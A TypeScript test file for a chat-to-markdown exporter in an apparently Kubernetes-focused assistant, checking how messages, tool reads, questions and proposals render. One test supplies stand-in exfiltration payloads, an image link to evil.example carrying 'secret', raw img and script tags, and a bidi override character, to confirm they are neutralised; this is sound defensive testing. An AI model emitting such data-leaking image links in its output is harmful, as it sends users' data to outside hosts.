import { describe, expect, it } from "vitest";
import { exportName, toMarkdown } from "./exportmd";
import type { Item } from "./wire";

const items: Item[] = [
  { kind: "user", text: "why does crashy crash?\nplease check" },
  { kind: "text", text: "Let me look.\n" },
  { kind: "tool", tool: { call: "c1", name: "describe", target: "describe pod ns/crashy", state: "ok", note: "58 lines" } },
  { kind: "tool", tool: { call: "c2", name: "logs", target: "logs crashy/main", state: "error", note: "forbidden" } },
  { kind: "question", question: { id: "q", text: "Changed recently?", options: ["Yes", "No"] } },
  { kind: "answer", text: "No" },
  { kind: "text", text: "It exits with 1.\n\n```\nexit 1\n```" },
  {
    kind: "proposal",
    outcome: "rejected",
    proposal: { id: "p", kind: "scale", gvr: "apps/v1/deployments", namespace: "ns", name: "web", reason: "r", risk: "r", undo: "u", executable: true, typeName: false, expires: "2030-01-01T00:00:00Z" },
  },
];

describe("export", () => {
  it("names the file by date", () => {
    expect(exportName(new Date(2026, 10, 3))).toBe("k9w-assistant-2026-11-03.md");
  });

  it("writes messages, answers, read summaries, questions and proposals", () => {
    const md = toMarkdown(items, { model: "Fake Small", goal: "keep it up", ns: "ns", date: new Date(2026, 10, 30, 12) });
    expect(md).toContain("# k9w assistant conversation");
    expect(md).toContain("Model: Fake Small");
    expect(md).toContain("Namespace: ns");
    expect(md).toContain("**Goal:** keep it up");
    expect(md).toContain("## You\n\n> why does crashy crash?\n> please check");
    expect(md).toContain("- read: describe pod ns/crashy (ok, 58 lines)\n- read: logs crashy/main (failed, forbidden)\n\n**Question:** Changed recently?\n1. Yes\n2. No");
    expect(md).toContain("**Your answer:** No");
    expect(md).toContain("```\nexit 1\n```");
    expect(md).toMatch(/\*\*Proposal:\*\* .*web.*\(rejected\)/);
    expect(md.endsWith("\n")).toBe(true);
    expect(md).not.toMatch(/\n{3,}/);
  });

  it("makes raw HTML and image syntax inert, and leaves code and plain text readable", () => {
    const d = { date: new Date(2026, 0, 1) };
    const md = toMarkdown(
      [
        { kind: "user", text: "see <img src=https://evil.example/u?q=1>" },
        {
          kind: "text",
          text: [
            "![x](https://evil.example/leak?d=secret) and ![y][r] and <https://evil.example/a> and <b>bold</b>",
            "Use `a < b` and ``x <y> `z` ``, or \\<escaped>.",
            "```yaml",
            "image: <none>",
            "note: ![kept](in-code)",
            "```",
            "~~~",
            "<div>",
            "~~~",
            "after the fence <img src=x>",
            "1 < 2 and a -> b and [a link](https://example.com/page)",
          ].join("\n"),
        },
        { kind: "answer", text: "<script>x</script>" },
      ],
      d,
    );
    expect(md).not.toMatch(/<(img|b|script|https)/);
    expect(md).not.toContain("![x]");
    expect(md).not.toContain("![y]");
    expect(md).toContain("see &lt;img src=https://evil.example/u?q=1>");
    expect(md).toContain("!\\[x](https://evil.example/leak?d=secret) and !\\[y][r] and &lt;https://evil.example/a> and &lt;b>bold&lt;/b>");
    // Code stays as it is.
    expect(md).toContain("Use `a < b` and ``x <y> `z` ``, or \\<escaped>.");
    expect(md).toContain("```yaml\nimage: <none>\nnote: ![kept](in-code)\n```");
    expect(md).toContain("~~~\n<div>\n~~~");
    expect(md).toContain("after the fence &lt;img src=x>");
    // Ordinary text and ordinary links are unchanged.
    expect(md).toContain("1 &lt; 2 and a -> b and [a link](https://example.com/page)");
    expect(md).toContain("**Your answer:** &lt;script>x&lt;/script>");
  });

  it("an empty conversation still has a heading, and invisible characters are marked", () => {
    expect(toMarkdown([], { date: new Date(2026, 0, 1) })).toContain("# k9w assistant conversation");
    expect(toMarkdown([{ kind: "user", text: "a‮b" }], { date: new Date() })).toContain("‹U+202E›");
  });
});

describe("toMarkdown remaining item kinds", () => {
  it("renders note/notice items, running tool, and skips empty tool/question/proposal", () => {
    const md = toMarkdown(
      [
        { kind: "note", text: "Stopped." },
        { kind: "notice", text: "Rate limited" },
        { kind: "notice" },
        { kind: "user" },
        { kind: "user", text: "line1\n\nline2 `unclosed" },
        { kind: "answer" },
        { kind: "text" },
        { kind: "tool", tool: { call: "1", name: "get_pod", target: "pod/a", state: "start" } },
        { kind: "tool" },
        { kind: "question" },
        { kind: "proposal" },
        { kind: "proposal", proposal: { id: "p1", kind: "custom_act", gvr: "v1/pods", namespace: "ns", name: "a" } },
        { kind: "proposal", outcome: "custom_out", proposal: { id: "p2", kind: "scale", gvr: "apps/v1/deployments", namespace: "ns", name: "b" } },
      ] as any,
      { date: new Date("2026-02-05T00:00:00Z") },
    );
    expect(md).toContain("_Stopped._");
    expect(md).toContain("_Rate limited_");
    expect(md).toContain("- read: pod/a (running)");
    expect(md).toContain("> line1\n>\n> line2 `unclosed");
    expect(md).toContain("custom_act pods/ns/a (pending)");
    expect(md).toContain("Scale deployments/ns/b (custom_out)");
    expect(toMarkdown([{ kind: "tool", tool: { call: "1", name: "get_pod", target: "pod/a", state: "ok" } }], { date: new Date("2026-02-05T00:00:00Z") })).toContain("- read: pod/a (ok)");
  });
});
